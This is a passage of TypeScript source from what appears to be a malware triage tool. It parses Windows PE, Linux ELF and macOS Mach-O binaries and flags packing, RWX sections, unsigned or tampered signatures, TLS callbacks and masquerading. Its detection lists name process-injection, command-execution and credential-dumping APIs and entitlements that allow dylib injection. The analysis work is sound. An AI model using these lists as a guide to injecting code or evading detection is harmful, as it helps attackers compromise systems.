
    const flags: string[] = [];
    if (w && x) flags.push('RWX 可写可执行');
    if (ent >= 7.1 && rawSize >= 256) flags.push('高熵(加壳/加密)');
    if (/^(UPX\d|\.vmp|\.themida|\.aspack|\.enigma|\.nsp|\.mpress|\.petite)/i.test(name)) {
      flags.push(`疑似加壳节区 (${name})`);
      compilerHints.add(`加壳特征: ${name}`);
    }
    if (name === '.gopclntab' || name === '.symtab') compilerHints.add('Go 编译器特征');

    sections.push({
      name,
      virtualAddr: `0x${va.toString(16).padStart(8, '0')}`,
      virtualSize: vs,
      rawOffset: rawPtr,
      rawSize,
      permissions: perms,
      entropy: ent,
      flags,
    });
    rawSecMeta.push({ va, vs, rawPtr, rawSize });
    if (rawPtr + rawSize > maxSectionEnd && rawPtr + rawSize <= bytes.length) {
      maxSectionEnd = rawPtr + rawSize;
    }

    if (w && x) {
      findings.push({
        id: `pe_rwx_${i}`,
        severity: 'high',
        category: '二进制结构',
        mitre: 'T1027',
        title: `PE 节区 ${name} 同时具备可写与可执行权限 (RWX)`,
        detail: `节区 ${name} (VA 0x${va.toString(16)}, 熵值 ${ent}) 具有 RWX 权限，常见于自解密加载器、加壳器或 Shellcode 注入载体。`,
      });
    }
    if (ent >= 7.2 && rawSize >= 512) {
      // .rsrc (icons/manifests/compressed resources) naturally has high entropy on benign signed PEs!
      if (name.toLowerCase() === '.rsrc') {
        findings.push({
          id: `pe_ent_${i}`,
          severity: 'low',
          category: '资源节高熵提示',
          title: `PE 资源节 .rsrc 信息熵较高 (${ent})`,
          detail: '常规程序图标/清单压缩也可导致 .rsrc 高熵，若非未知签名样本一般属正常；若为未知样本需核查是否藏匿加密载荷。',
        });
      } else {
        findings.push({
          id: `pe_ent_${i}`,
          severity: 'high',
          category: '加壳/加密',
          mitre: 'T1027.002',
          title: `PE 节区 ${name} 信息熵高达 ${ent}（疑似加壳或内置加密载荷）`,
          detail: `正常代码节区熵值一般在 5.5–6.6 之间，熵值 >= 7.2 高度提示经过 UPX/VMProtect 压缩加壳或包含加密 Shellcode/配置。`,
        });
      }
    }
  }

  const rvaToOffset = (rva: number): number => {
    for (const s of rawSecMeta) {
      const span = Math.max(s.vs, s.rawSize);
      if (rva >= s.va && rva < s.va + span) {
        const off = s.rawPtr + (rva - s.va);
        return off < bytes.length ? off : -1;
      }
    }
    return rva < bytes.length ? rva : -1;
  };

  // Parse Import Directory (DataDirectory[1])
  const libraries: Array<{ name: string; functions: string[] }> = [];
  const suspiciousApis: SuspiciousApiHit[] = [];
  const impDir = getDataDir(1);
  if (impDir.rva > 0) {
    let impOff = rvaToOffset(impDir.rva);
    let guard = 0;
    while (impOff >= 0 && impOff + 20 <= bytes.length && guard < 128) {
      guard++;
      const origFirstThunk = dv.getUint32(impOff, true);
      const nameRva = dv.getUint32(impOff + 12, true);
      const firstThunk = dv.getUint32(impOff + 16, true);
      if (origFirstThunk === 0 && nameRva === 0 && firstThunk === 0) break;

      const nameOff = rvaToOffset(nameRva);
      const dllName = nameOff >= 0 ? readAscii(bytes, nameOff, 128) : '(unknown.dll)';
      if (/^mscoree\.dll$/i.test(dllName)) compilerHints.add('.NET CLR 托管程序');

      const funcs: string[] = [];
      const thunkRva = origFirstThunk || firstThunk;
      let thunkOff = thunkRva ? rvaToOffset(thunkRva) : -1;
      const step = isPE64 ? 8 : 4;
      let fGuard = 0;
      while (thunkOff >= 0 && thunkOff + step <= bytes.length && fGuard < 256) {
        fGuard++;
        const lo = dv.getUint32(thunkOff, true);
        const hi = isPE64 ? dv.getUint32(thunkOff + 4, true) : 0;
        if (lo === 0 && hi === 0) break;
        const isOrdinal = isPE64 ? Boolean(hi & 0x80000000) : Boolean(lo & 0x80000000);
        if (isOrdinal) {
          funcs.push(`Ordinal#${lo & 0xffff}`);
        } else {
          const hintNameOff = rvaToOffset(lo);
          if (hintNameOff >= 0 && hintNameOff + 2 < bytes.length) {
            const fn = readAscii(bytes, hintNameOff + 2, 128);
            if (fn) {
              funcs.push(fn);
              for (const rule of PE_SUSPICIOUS_API_RULES) {
                if (rule.patterns.test(fn)) {
                  suspiciousApis.push({
                    category: rule.category,
                    api: fn,
                    library: dllName,
                    severity: rule.severity,
                  });
                  break;
                }
              }
            }
          }
        }
        thunkOff += step;
      }

      if (dllName) libraries.push({ name: dllName, functions: funcs });
      impOff += 20;
    }
  }

  // Group suspicious API findings by category
  const byCat = new Map<string, SuspiciousApiHit[]>();
  for (const hit of suspiciousApis) {
    const arr = byCat.get(hit.category) || [];
    arr.push(hit);
    byCat.set(hit.category, arr);
  }
  for (const [cat, hits] of byCat.entries()) {
    const sev: HostSeverity = hits.some((h) => h.severity === 'critical')
      ? 'critical'
      : hits.some((h) => h.severity === 'high')
        ? 'high'
        : 'medium';
    findings.push({
      id: `pe_api_${cat}`,
      severity: sev,
      category: '高危导入 API',
      mitre: cat.includes('注入') ? 'T1055' : cat.includes('凭证') ? 'T1003' : 'T1106',
      title: `导入敏感 Windows API：${cat} (${hits.length} 个)`,
      detail: hits.map((h) => `${h.library}!${h.api}`).join(', '),
    });
  }

  // Parse Export Directory (DataDirectory[0])
  const exportsList: string[] = [];
  const expDir = getDataDir(0);
  if (expDir.rva > 0) {
    const expOff = rvaToOffset(expDir.rva);
    if (expOff >= 0 && expOff + 40 <= bytes.length) {
      const numNames = Math.min(200, dv.getUint32(expOff + 24, true));
      const namesRva = dv.getUint32(expOff + 32, true);
      const namesOff = rvaToOffset(namesRva);
      if (namesOff >= 0) {
        for (let i = 0; i < numNames; i++) {
          if (namesOff + i * 4 + 4 > bytes.length) break;
          const fnRva = dv.getUint32(namesOff + i * 4, true);
          const fnOff = rvaToOffset(fnRva);
          if (fnOff >= 0) {
            const fn = readAscii(bytes, fnOff, 128);
            if (fn) exportsList.push(fn);
          }
        }
      }
    }
  }

  // Parse Debug PDB path (DataDirectory[6] + fallback scan for RSDS)
  let pdbPath: string | undefined;
  const dbgDir = getDataDir(6);
  if (dbgDir.rva > 0 && dbgDir.size >= 28) {
    const dbgOff = rvaToOffset(dbgDir.rva);
    if (dbgOff >= 0 && dbgOff + 28 <= bytes.length) {
      const dbgType = dv.getUint32(dbgOff + 12, true);
      const ptrRaw = dv.getUint32(dbgOff + 24, true);
      if (dbgType === 2 && ptrRaw > 0 && ptrRaw + 24 < bytes.length) {
        const sig = readAscii(bytes, ptrRaw, 4);
        if (sig === 'RSDS') {
          pdbPath = readAscii(bytes, ptrRaw + 24, 260);
        }
      }
    }
  }
  if (!pdbPath) {
    // Quick fallback scan for RSDS signature
    for (let i = 0; i < bytes.length - 30; i++) {
      if (
        bytes[i] === 0x52 &&
        bytes[i + 1] === 0x53 &&
        bytes[i + 2] === 0x44 &&
        bytes[i + 3] === 0x53
      ) {
        const candidate = readAscii(bytes, i + 24, 260);
        if (/\.pdb$/i.test(candidate)) {
          pdbPath = candidate;
          break;
        }
      }
    }
  }
  if (pdbPath) {
    findings.push({
      id: 'pe_pdb',
      severity: 'low',
      category: '编译溯源信息',
      title: '发现未剥离的 PDB 调试符号路径（溯源线索）',
      detail: `PDB 路径：${pdbPath}`,
    });
  }

  // Parse Authenticode Security Directory (DataDirectory[4] uses FILE OFFSET!)
  const secDir = getDataDir(4);
  const hashFns = { md5: computeMD5, sha1: computeSHA1, sha256: computeSHA256 };
  let signature: SignatureInfo = {
    signed: false,
    type: 'Unsigned',
    statusLabel: '未包含数字签名 (Unsigned)',
    subjects: [],
    issuers: [],
    dates: [],
  };

  if (secDir.rva > 0 && secDir.size >= 8 && secDir.rva + secDir.size <= bytes.length) {
    const certBlob = bytes.subarray(secDir.rva + 8, secDir.rva + secDir.size);
    const parsedCert = parseDerCertMetadata(certBlob);
    const verification = verifyPeAuthenticode(
      bytes,
      optOffset,
      dataDirOffset,
      secDir.rva,
      secDir.size,
      hashFns,
      parsedCert.dates,
      fileName,
    );
    signature = {
      signed: true,
      type: 'Authenticode (PKCS#7)',
      statusLabel:
        verification.integrityStatus === 'tampered'
          ? 'Authenticode 完整性校验失败（签名后已被篡改！）'
          : verification.integrityStatus === 'valid'
            ? parsedCert.subjects.length > 0
              ? `Authenticode ${verification.algorithm} 完整性校验通过 (${parsedCert.subjects[0]})`
              : `Authenticode ${verification.algorithm} 完整性校验通过`
            : parsedCert.subjects.length > 0
              ? `包含 Authenticode 签名 (${parsedCert.subjects[0]})`
              : '包含 Authenticode PKCS#7 签名块',
      subjects: parsedCert.subjects,
      issuers: parsedCert.issuers,
      dates: parsedCert.dates,
      rawSize: secDir.size,
      verification,
    };
    if (verification.integrityStatus === 'tampered') {
      findings.push({
        id: 'pe_sig_tampered',
        severity: 'critical',
        category: '数字签名防篡改',
        mitre: 'T1553.002',
        title: `Windows PE Authenticode ${verification.algorithm} 完整性校验失败（签名后被篡改！）`,
        detail: `签名声明摘要 ${verification.expectedDigest} 与实际 PE 映像计算摘要 ${verification.computedDigest} 不一致，二进制已被修改！`,
      });
    } else if (verification.certExpired) {
      findings.push({
        id: 'pe_sig_expired',
        severity: 'medium',
        category: '数字签名',
        mitre: 'T1553.002',
        title: 'PE 数字签名证书已超过有效期',
        detail: `证书时间节点：${parsedCert.dates.join(' → ')}（需结合时间戳与本地 signtool 复核）。`,
      });
    }
    if (secDir.rva + secDir.size > maxSectionEnd) {
      maxSectionEnd = secDir.rva + secDir.size;
    }
  } else {
    signature.verification = verifyPeAuthenticode(bytes, optOffset, dataDirOffset, 0, 0, hashFns, [], fileName);
    findings.push({
      id: 'pe_unsigned',
      severity: 'medium',
      category: '数字签名',
      title: 'Windows 可执行程序未经过数字签名',
      detail: 'PE 文件的 Security Directory 为空，缺少 Authenticode 签名，需结合哈希与行为重点核查来源。',
    });
  }

  // Check Overlay Data past sections & signature
  let overlay: BinaryInfo['overlay'];
  if (bytes.length - maxSectionEnd >= 64) {
    const ovSize = bytes.length - maxSectionEnd;
    const ovEnt = calcEntropy(bytes, maxSectionEnd, ovSize);
    const ovMagic = readAscii(bytes, maxSectionEnd, 8);
    let hint = '未知尾部附加数据';
    if (ovMagic.startsWith('PK')) hint = '附加 ZIP / 自解压归档';
    else if (ovMagic.startsWith('MZ')) hint = '疑似嵌套第二个 PE 可执行文件！';
    else if (ovEnt >= 7.2) hint = '高熵加密/压缩附加块（常见于加载器配置或 PyInstaller 归档）';

    overlay = { offset: maxSectionEnd, size: ovSize, entropy: ovEnt, hint };
    findings.push({
      id: 'pe_overlay',
      severity: ovMagic.startsWith('MZ') || ovEnt >= 7.2 ? 'high' : 'low',
      category: '尾部附加数据',
      mitre: 'T1027',
      title: `检测到 PE Overlay 尾部附加数据 (${(ovSize / 1024).toFixed(1)} KB)`,
      detail: `位于偏移 0x${maxSectionEnd.toString(16)}，熵值 ${ovEnt} — ${hint}`,
    });
  }

  // Quick compiler hints
  const probeText = readAscii(bytes, 0, Math.min(bytes.length, 262144));
  if (/Go build ID:|go1\.\d+/i.test(probeText)) compilerHints.add('Go (Golang)');
  if (/rustc|cargo/i.test(probeText)) compilerHints.add('Rust');
  if (/PyInstaller|MEI01/i.test(probeText)) compilerHints.add('PyInstaller (Python 打包)');
  if (/UPX!/i.test(probeText)) compilerHints.add('UPX 加壳');

  // Deep VirusTotal / PEstudio PE Metadata: Resources (VS_VERSION_INFO + Manifest), Rich Header, Imphash, TLS, CheckSum, .NET
  const rsrcDir = getDataDir(2);
  const { versionInfo, manifest, resources } = parsePeResources(
    bytes,
    rsrcDir.rva,
    rsrcDir.size,
    rvaToOffset,
    calcEntropy,
  );
  const richHeader = parsePeRichHeader(bytes, peOffset, computeMD5);
  const imphash = computePeImphash(libraries, computeMD5);
  const tlsDir = getDataDir(9);
  const tlsCallbacks = parsePeTlsCallbacks(bytes, tlsDir.rva, isPE64, imageBaseBig, rvaToOffset);
  const clrDir = getDataDir(14);
  const isDotNet = clrDir.rva > 0 && clrDir.size >= 16;
  if (isDotNet) compilerHints.add('.NET CLR 托管程序');

  const computedChecksumVal = bytes.length <= 16 * 1024 * 1024 ? computePeChecksum(bytes, optOffset + 64) : 0;
  const checksumValid = headerChecksumVal > 0 && computedChecksumVal > 0 ? headerChecksumVal === computedChecksumVal : undefined;

  let entryPointSection: string | undefined;
  if (epRva > 0) {
    for (let i = 0; i < rawSecMeta.length; i++) {
      const m = rawSecMeta[i];
      const span = Math.max(m.vs, m.rawSize);
      if (epRva >= m.va && epRva < m.va + span) {
        entryPointSection = sections[i]?.name;
        break;
      }
    }
  }

  // OriginalFilename Masquerading Detection (T1036.003)
  if (versionInfo?.originalFilename) {
    const origBase = versionInfo.originalFilename.trim().toLowerCase().replace(/\.(exe|dll|sys|mui)$/i, '');
    const currBase = fileName.trim().toLowerCase().replace(/\.(exe|dll|sys|bin|tmp)$/i, '');
    if (
      origBase.length >= 3 &&
      currBase.length >= 3 &&
      origBase !== currBase &&
      !currBase.includes(origBase) &&
      !origBase.includes(currBase) &&
      !/^(sample|test|upload|payload|file|bin|tmp)$/i.test(currBase)
    ) {
      findings.push({
        id: 'pe_orig_name_mismatch',
        severity: 'high',
        category: '文件名伪装 (Masquerading)',
        mitre: 'T1036.003',
        title: `PE 内部原始文件名 (${versionInfo.originalFilename}) 与当前文件名 (${fileName}) 不一致`,
        detail: `版本资源 VS_VERSION_INFO 声明 OriginalFilename="${versionInfo.originalFilename}"（产品: ${versionInfo.productName || '未知'} / 公司: ${versionInfo.companyName || '未知'}），重命名系统或攻击工具是常见的规避检测手法。`,
      });
    }
  }

  if (tlsCallbacks.length > 0) {
    findings.push({
      id: 'pe_tls_callbacks',
      severity: 'high',
      category: '反调试与预入口执行',
      mitre: 'T1055',
      title: `PE 包含 ${tlsCallbacks.length} 个 TLS Callback 回调函数（早于 EntryPoint 执行）`,
      detail: `TLS 回调地址：${tlsCallbacks.join(', ')}。恶意样本常借此在主入口点之前执行反调试或解密壳代码。`,
    });
  }

  if (manifest?.requestedExecutionLevel === 'requireAdministrator' && !signature.signed) {
    findings.push({
      id: 'pe_uac_admin_unsigned',
      severity: 'medium',
      category: '权限请求',
      mitre: 'T1548.002',
      title: '未签名 PE 在 Manifest 中请求管理员权限 (requireAdministrator)',
      detail: `清单声明 requestedExecutionLevel="requireAdministrator" 且文件无数字签名，运行将触发 UAC 提权弹窗。`,
    });
  }

  const authentihash =
    signature.verification?.computedDigest || signature.verification?.expectedDigest || undefined;

  return {
    platform: 'Windows',
    formatLabel: isPE64 ? 'PE32+ (64-bit)' : 'PE32 (32-bit)',
    architecture,
    subType: isSys ? '内核驱动 (.sys)' : isDll ? `动态链接库 (.dll) · ${subsystem}` : `可执行程序 (.exe) · ${subsystem}`,
    entryPoint,
    compileTime,
    compileTimeSuspicious,
    mitigations,
    sections,
    libraries,
    suspiciousApis,
    exports: exportsList,
    pdbPath,
    compilerHints: Array.from(compilerHints),
    overlay,
    signature,
    extended: {
      imphash,
      authentihash,
      richHeaderHash: richHeader?.hashMd5,
      versionInfo,
      manifest,
      resources: resources.length > 0 ? resources : undefined,
      richHeader,
      imageBase: imageBaseStr,
      sectionAlignment: sectionAlignmentStr,
      fileAlignment: fileAlignmentStr,
      linkerVersion: linkerVersionStr,
      osVersion: osVersionStr,
      subsystemVersion: subsystemVersionStr,
      headerChecksum: headerChecksumVal ? `0x${headerChecksumVal.toString(16).padStart(8, '0')}` : undefined,
      computedChecksum: computedChecksumVal ? `0x${computedChecksumVal.toString(16).padStart(8, '0')}` : undefined,
      checksumValid,
      entryPointSection,
      isDotNet,
      tlsCallbacks: tlsCallbacks.length > 0 ? tlsCallbacks : undefined,
    },
  };
}

/* ============================================================================
   5. Linux ELF (32/64-bit) Parser
   ============================================================================ */

const ELF_SUSPICIOUS_APIS = [
  { cat: '内存执行与进程注入', sev: 'critical' as HostSeverity, re: /^(ptrace|memfd_create|process_vm_writev|mprotect|execveat)$/ },
  { cat: '命令执行与动态加载', sev: 'high' as HostSeverity, re: /^(execve|system|popen|dlopen|dlsym|prctl|setuid|setgid|seteuid)$/ },
  { cat: '网络外联与监听', sev: 'medium' as HostSeverity, re: /^(socket|connect|bind|listen|accept|sendto|recvfrom)$/ },
];

function parseELF(bytes: Uint8Array, findings: ArtifactFinding[]): BinaryInfo | undefined {
  if (bytes.length < 52 || bytes[0] !== 0x7f || bytes[1] !== 0x45 || bytes[2] !== 0x4c || bytes[3] !== 0x46) {
    return undefined;
  }
  const dv = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
  const is64 = bytes[4] === 2;
  const le = bytes[5] === 1;

  const u16 = (o: number) => dv.getUint16(o, le);
  const u32 = (o: number) => dv.getUint32(o, le);
  const u64 = (o: number) => {
    const lo = dv.getUint32(le ? o : o + 4, le);
    const hi = dv.getUint32(le ? o + 4 : o, le);
    return hi * 0x100000000 + lo;
  };

  const eType = u16(16);
  const eMachine = u16(18);
  const eEntry = is64 ? u64(24) : u32(24);
  const ePhoff = is64 ? u64(32) : u32(28);
  const eShoff = is64 ? u64(40) : u32(32);
  const ePhentsize = u16(is64 ? 54 : 42);
  const ePhnum = u16(is64 ? 56 : 44);
  const eShentsize = u16(is64 ? 58 : 46);
  const eShnum = u16(is64 ? 60 : 48);
  const eShstrndx = u16(is64 ? 62 : 50);

  const typeMap: Record<number, string> = {
    1: '可重定位目标文件 (REL)',
    2: '可执行程序 (EXEC)',
    3: '共享库 / PIE 可执行文件 (DYN)',
    4: '核心转储 (CORE)',
  };
  const machMap: Record<number, string> = {
    3: 'x86 (i386)',
    40: 'ARM (32-bit)',
    62: 'x86_64 (AMD64)',
    183: 'AArch64 (ARM64)',
    243: 'RISC-V',
    8: 'MIPS',
  };

  // Parse Program Headers (NX / RELRO / PT_INTERP)
  let hasInterp = false;
  let interpPath = '';
  let nxEnabled = true;
  let hasRelro = false;
  const isPie = eType === 3;

  for (let i = 0; i < Math.min(ePhnum, 64); i++) {
    const off = ePhoff + i * ePhentsize;
    if (off + ePhentsize > bytes.length) break;
    const pType = u32(off);
    const pFlags = is64 ? u32(off + 4) : u32(off + 24);
    const pOffset = is64 ? u64(off + 8) : u32(off + 4);
    const pFilesz = is64 ? u64(off + 32) : u32(off + 16);

    if (pType === 3) {
      // PT_INTERP
      hasInterp = true;
      if (pOffset < bytes.length) interpPath = readAscii(bytes, pOffset, Math.min(pFilesz, 128));
    } else if (pType === 0x6474e551) {
      // PT_GNU_STACK
      if (pFlags & 0x1) nxEnabled = false;
    } else if (pType === 0x6474e552) {
      // PT_GNU_RELRO
      hasRelro = true;
    }
  }

  // Parse Section Headers
  const sections: BinarySection[] = [];
  const compilerHints = new Set<string>();
  let shstrOff = 0;
  if (eShoff > 0 && eShstrndx < eShnum && eShoff + (eShstrndx + 1) * eShentsize <= bytes.length) {
    const strHdr = eShoff + eShstrndx * eShentsize;
    shstrOff = is64 ? u64(strHdr + 24) : u32(strHdr + 16);
  }

  let hasSymtab = false;
  let buildId: string | undefined;
  let dynStrOff = -1;
  let dynStrSize = 0;
  let dynOff = -1;
  let dynSize = 0;
  let dynSymOff = -1;
  let dynSymSize = 0;
  let dynSymEntSize = is64 ? 24 : 16;

  for (let i = 0; i < Math.min(eShnum, 96); i++) {
    const off = eShoff + i * eShentsize;
    if (off + eShentsize > bytes.length) break;
    const shNameIdx = u32(off);
    const shType = u32(off + 4);
    const shFlags = is64 ? u64(off + 8) : u32(off + 8);
    const shAddr = is64 ? u64(off + 16) : u32(off + 12);
    const shOffset = is64 ? u64(off + 24) : u32(off + 16);
    const shSize = is64 ? u64(off + 32) : u32(off + 20);
    const shEntsize = is64 ? u64(off + 56) : u32(off + 36);

    const name = shstrOff > 0 ? readAscii(bytes, shstrOff + shNameIdx, 64) : `sec_${i}`;
    if (!name && i === 0) continue;

    if (name === '.symtab') hasSymtab = true;
    if (name === '.gopclntab' || name === '.go.buildinfo') compilerHints.add('Go (Golang)');
    if (name === '.comment' && shOffset + shSize <= bytes.length) {
      const cmt = readAscii(bytes, shOffset, Math.min(shSize, 128));
      if (cmt) compilerHints.add(cmt);
    }
    if (name === '.note.gnu.build-id' && shOffset + 16 < bytes.length && shSize >= 20) {
      const namesz = u32(shOffset);
      const descsz = u32(shOffset + 4);
      const descStart = shOffset + 12 + Math.ceil(namesz / 4) * 4;
      if (descStart + descsz <= bytes.length && descsz <= 64) {
        buildId = toHexBytes(bytes.subarray(descStart, descStart + descsz));
      }
    }
    if (name === '.dynstr') {
      dynStrOff = shOffset;
      dynStrSize = shSize;
    }
    if (shType === 6 || name === '.dynamic') {
      dynOff = shOffset;
      dynSize = shSize;
    }
    if (shType === 11 || name === '.dynsym') {
      dynSymOff = shOffset;
      dynSymSize = shSize;
      if (shEntsize > 0) dynSymEntSize = shEntsize;
    }

    const w = Boolean(shFlags & 0x1);
    const a = Boolean(shFlags & 0x2);
    const x = Boolean(shFlags & 0x4);
    const perms = `${a ? 'R' : '-'}${w ? 'W' : '-'}${x ? 'X' : '-'}`;
    const ent = shType !== 8 && shSize > 0 && shOffset < bytes.length ? calcEntropy(bytes, shOffset, shSize) : 0;
    const flags: string[] = [];
    if (w && x) flags.push('RWX 可写可执行');
    if (ent >= 7.2 && shSize >= 512) flags.push('高熵(加壳/加密)');

    sections.push({
      name: name || `(sec_${i})`,
      virtualAddr: `0x${shAddr.toString(16).padStart(8, '0')}`,
      virtualSize: shSize,
      rawOffset: shOffset,
      rawSize: shType === 8 ? 0 : shSize,
      permissions: perms,
      entropy: ent,
      flags,
    });
  }

  // Extract DT_NEEDED libraries, DT_SONAME, DT_RPATH / DT_RUNPATH & dynamic imported symbols
  const neededLibs: string[] = [];
  let elfSoname: string | undefined;
  const elfRpaths: string[] = [];
  if (dynOff >= 0 && dynStrOff >= 0) {
    const step = is64 ? 16 : 8;
    for (let o = dynOff; o + step <= Math.min(bytes.length, dynOff + dynSize); o += step) {
      const tag = is64 ? u64(o) : u32(o);
      const val = is64 ? u64(o + 8) : u32(o + 4);
      if (tag === 0) break;
      if (tag === 1 && val < dynStrSize) {
        const lib = readAscii(bytes, dynStrOff + val, 128);
        if (lib) neededLibs.push(lib);
      } else if (tag === 14 && val < dynStrSize) {
        elfSoname = readAscii(bytes, dynStrOff + val, 128) || undefined;
      } else if ((tag === 15 || tag === 29) && val < dynStrSize) {
        const rp = readAscii(bytes, dynStrOff + val, 256);
        if (rp) elfRpaths.push(...rp.split(':').filter(Boolean));
      }
    }
  }
  const riskyElfRpaths = elfRpaths.filter((p) => /^(\.|\/tmp|\/var\/tmp|\/dev\/shm)/i.test(p));
  if (riskyElfRpaths.length > 0) {
    findings.push({
      id: 'elf_risky_rpath',
      severity: 'high',
      category: '动态库劫持风险',
      mitre: 'T1574.006',
      title: `ELF 配置了非常规 RPATH / RUNPATH (${riskyElfRpaths.length} 项)`,
      detail: `RPATH=${riskyElfRpaths.join(':')}，存在共享库劫持或从临时目录加载恶意 .so 的风险。`,
    });
  }

  const importedSyms: string[] = [];
  const exportedSyms: string[] = [];
  const suspiciousApis: SuspiciousApiHit[] = [];
  if (dynSymOff >= 0 && dynStrOff >= 0) {
    const count = Math.min(500, Math.floor(dynSymSize / dynSymEntSize));
    for (let i = 1; i < count; i++) {
      const o = dynSymOff + i * dynSymEntSize;
      if (o + dynSymEntSize > bytes.length) break;
      const stName = u32(o);
      const stShndx = is64 ? u16(o + 6) : u16(o + 14);
      if (stName === 0 || stName >= dynStrSize) continue;
      const sym = readAscii(bytes, dynStrOff + stName, 128);
      if (!sym) continue;
      if (stShndx === 0) {
        importedSyms.push(sym);
        for (const r of ELF_SUSPICIOUS_APIS) {
          if (r.re.test(sym)) {
            suspiciousApis.push({
              category: r.cat,
              api: sym,
              library: neededLibs[0] || 'libc',
              severity: r.sev,
            });
            break;
          }
        }
      } else if (exportedSyms.length < 150) {
        exportedSyms.push(sym);
      }
    }
  }

  if (!hasInterp) {
    compilerHints.add('静态链接 (Static Linked)');
    findings.push({
      id: 'elf_static',
      severity: 'medium',
      category: '链接特征',
      title: 'ELF 程序为静态链接（无 PT_INTERP 动态加载器）',
      detail: '攻击工具（如 Go/C 编写的跨发行版木马、隧道代理、矿机）常采用静态链接以兼容任意 Linux 宿主环境。',
    });
  }
  if (!hasSymtab && eShnum > 0) {
    compilerHints.add('已剥离符号表 (Stripped)');
  }
  if (eShnum === 0) {
    findings.push({
      id: 'elf_noshdr',
      severity: 'high',
      category: '加壳/混淆',
      mitre: 'T1027.002',
      title: 'ELF 节区头表缺失 (Section Headers = 0)',
      detail: '常见于 UPX 加壳或人为抹除节区表的恶意 ELF 载荷。',
    });
  }
  if (!nxEnabled) {
    findings.push({
      id: 'elf_execstack',
      severity: 'high',
      category: '安全缓解缺失',
      title: 'ELF 栈区域可执行 (PT_GNU_STACK = RWE)',
      detail: '缺少 NX 保护，或程序刻意启用了可执行栈以运行内存载荷。',
    });
  }
  if (suspiciousApis.length > 0) {
    findings.push({
      id: 'elf_apis',
      severity: suspiciousApis.some((s) => s.severity === 'critical') ? 'critical' : 'high',
      category: '敏感动态符号',
      mitre: 'T1059',
      title: `ELF 导入高危 Linux 系统调用/库函数 (${suspiciousApis.length} 个)`,
      detail: suspiciousApis.map((s) => `${s.api} (${s.category})`).join(', '),
    });
  }

  const libsOutput: Array<{ name: string; functions: string[] }> = neededLibs.map((n, idx) => ({
    name: n,
    functions: idx === 0 ? importedSyms.slice(0, 80) : [],
  }));
  if (libsOutput.length === 0 && importedSyms.length > 0) {
    libsOutput.push({ name: '(Dynamic Symbols)', functions: importedSyms.slice(0, 80) });
  }

  const elfOsAbiMap: Record<number, string> = {
    0: 'UNIX - System V',
    3: 'UNIX - GNU/Linux',
    9: 'FreeBSD',
    12: 'OpenBSD',
  };
  const elfProbe = readAscii(bytes, 0, Math.min(bytes.length, 262144));
  const goVerMatch = elfProbe.match(/\b(go1\.\d+(?:\.\d+)?)\b/);
  const commentHint = Array.from(compilerHints).find((h) => /GCC:|clang|rustc/i.test(h));

  return {
    platform: 'Linux',
    formatLabel: `${is64 ? 'ELF64' : 'ELF32'} (${le ? 'Little-Endian' : 'Big-Endian'})`,
    architecture: machMap[eMachine] || `Machine #${eMachine}`,
    subType: `${typeMap[eType] || `Type #${eType}`}${interpPath ? ` · ${interpPath}` : ' · Static'}`,
    entryPoint: `0x${eEntry.toString(16).padStart(8, '0')}`,
    mitigations: [
      { name: 'NX / DEP', enabled: nxEnabled, riskNote: '栈可执行' },
      { name: 'PIE', enabled: isPie },
      { name: 'RELRO', enabled: hasRelro },
      { name: 'Dynamic Link', enabled: hasInterp },
      { name: 'Symbols Kept', enabled: hasSymtab },
    ],
    sections,
    libraries: libsOutput,
    suspiciousApis,
    exports: exportedSyms,
    buildId,
    compilerHints: Array.from(compilerHints),
    signature: {
      signed: false,
      type: 'Unsigned',
      statusLabel: 'ELF 标准格式默认无内嵌签名（核对 Build-ID 与 SHA-256）',
      subjects: [],
      issuers: [],
      dates: [],
    },
    extended: {
      osAbi: elfOsAbiMap[bytes[7]] || `ABI #${bytes[7]}`,
      interpreter: interpPath || 'Static Linked (无动态解释器)',
      soname: elfSoname,
      elfRpaths: elfRpaths.length > 0 ? elfRpaths : undefined,
      compilerComment: commentHint,
      goVersion: goVerMatch?.[1],
      importedSymCount: importedSyms.length,
      exportedSymCount: exportedSyms.length,
    },
  };
}

/* ============================================================================
   6. macOS Mach-O & Universal Fat Binary Parser (incl. LC_CODE_SIGNATURE!)
   ============================================================================ */

const MACHO_RISKY_ENTITLEMENTS: Array<{ key: string; desc: string }> = [
  { key: 'com.apple.security.get-task-allow', desc: '允许调试器附加/注入进程' },
  { key: 'com.apple.security.cs.disable-library-validation', desc: '禁用动态库签名校验（可加载任意 dylib）' },
  { key: 'com.apple.security.cs.allow-dyld-environment-variables', desc: '允许 DYLD_INSERT_LIBRARIES 注入' },
  { key: 'com.apple.security.cs.allow-unsigned-executable-memory', desc: '允许分配未签名可执行内存 (JIT/Shellcode)' },
  { key: 'com.apple.security.automation.apple-events', desc: '允许通过 AppleEvents 操控其他应用' },
  { key: 'com.apple.security.cs.debugger', desc: '具备进程调试权限' },
];

function parseMachOCodeSignature(blob: Uint8Array, findings: ArtifactFinding[]): SignatureInfo {
  const sig: SignatureInfo = {
    signed: true,
    type: 'macOS CodeSignature',
    statusLabel: '包含 LC_CODE_SIGNATURE 签名块',
    flags: [],
    subjects: [],
    issuers: [],
    dates: [],
    riskyEntitlements: [],
    rawSize: blob.length,
  };
  if (blob.length < 12) return sig;
  const dv = new DataView(blob.buffer, blob.byteOffset, blob.byteLength);
  const magic = dv.getUint32(0, false); // SuperBlob is ALWAYS Big-Endian!
  if (magic !== 0xfade0cc0) return sig;
  const count = Math.min(32, dv.getUint32(8, false));

  for (let i = 0; i < count; i++) {
    const idxOff = 12 + i * 8;
    if (idxOff + 8 > blob.length) break;
    const slotOffset = dv.getUint32(idxOff + 4, false);
    if (slotOffset + 8 > blob.length) continue;
    const subMagic = dv.getUint32(slotOffset, false);
    const subLen = dv.getUint32(slotOffset + 4, false);
    if (slotOffset + subLen > blob.length) continue;

    if (subMagic === 0xfade0c02 && subLen >= 44) {
      // CS_CodeDirectory
      const version = dv.getUint32(slotOffset + 8, false);
      const flags = dv.getUint32(slotOffset + 12, false);
      const identOffset = dv.getUint32(slotOffset + 20, false);
      if (identOffset > 0 && slotOffset + identOffset < blob.length) {
        sig.identifier = readAscii(blob, slotOffset + identOffset, 180);
      }
      if (version >= 0x20200 && subLen >= 52) {
        const teamOff = dv.getUint32(slotOffset + 48, false);
        if (teamOff > 0 && slotOffset + teamOff < blob.length) {
          sig.teamId = readAscii(blob, slotOffset + teamOff, 64);
        }
      }
      const fl: string[] = [];
      if (flags & 0x0002) fl.push('Ad-Hoc 临时自签');
      if (flags & 0x10000) fl.push('Hardened Runtime');
      if (flags & 0x20000) fl.push('Linker Signed');
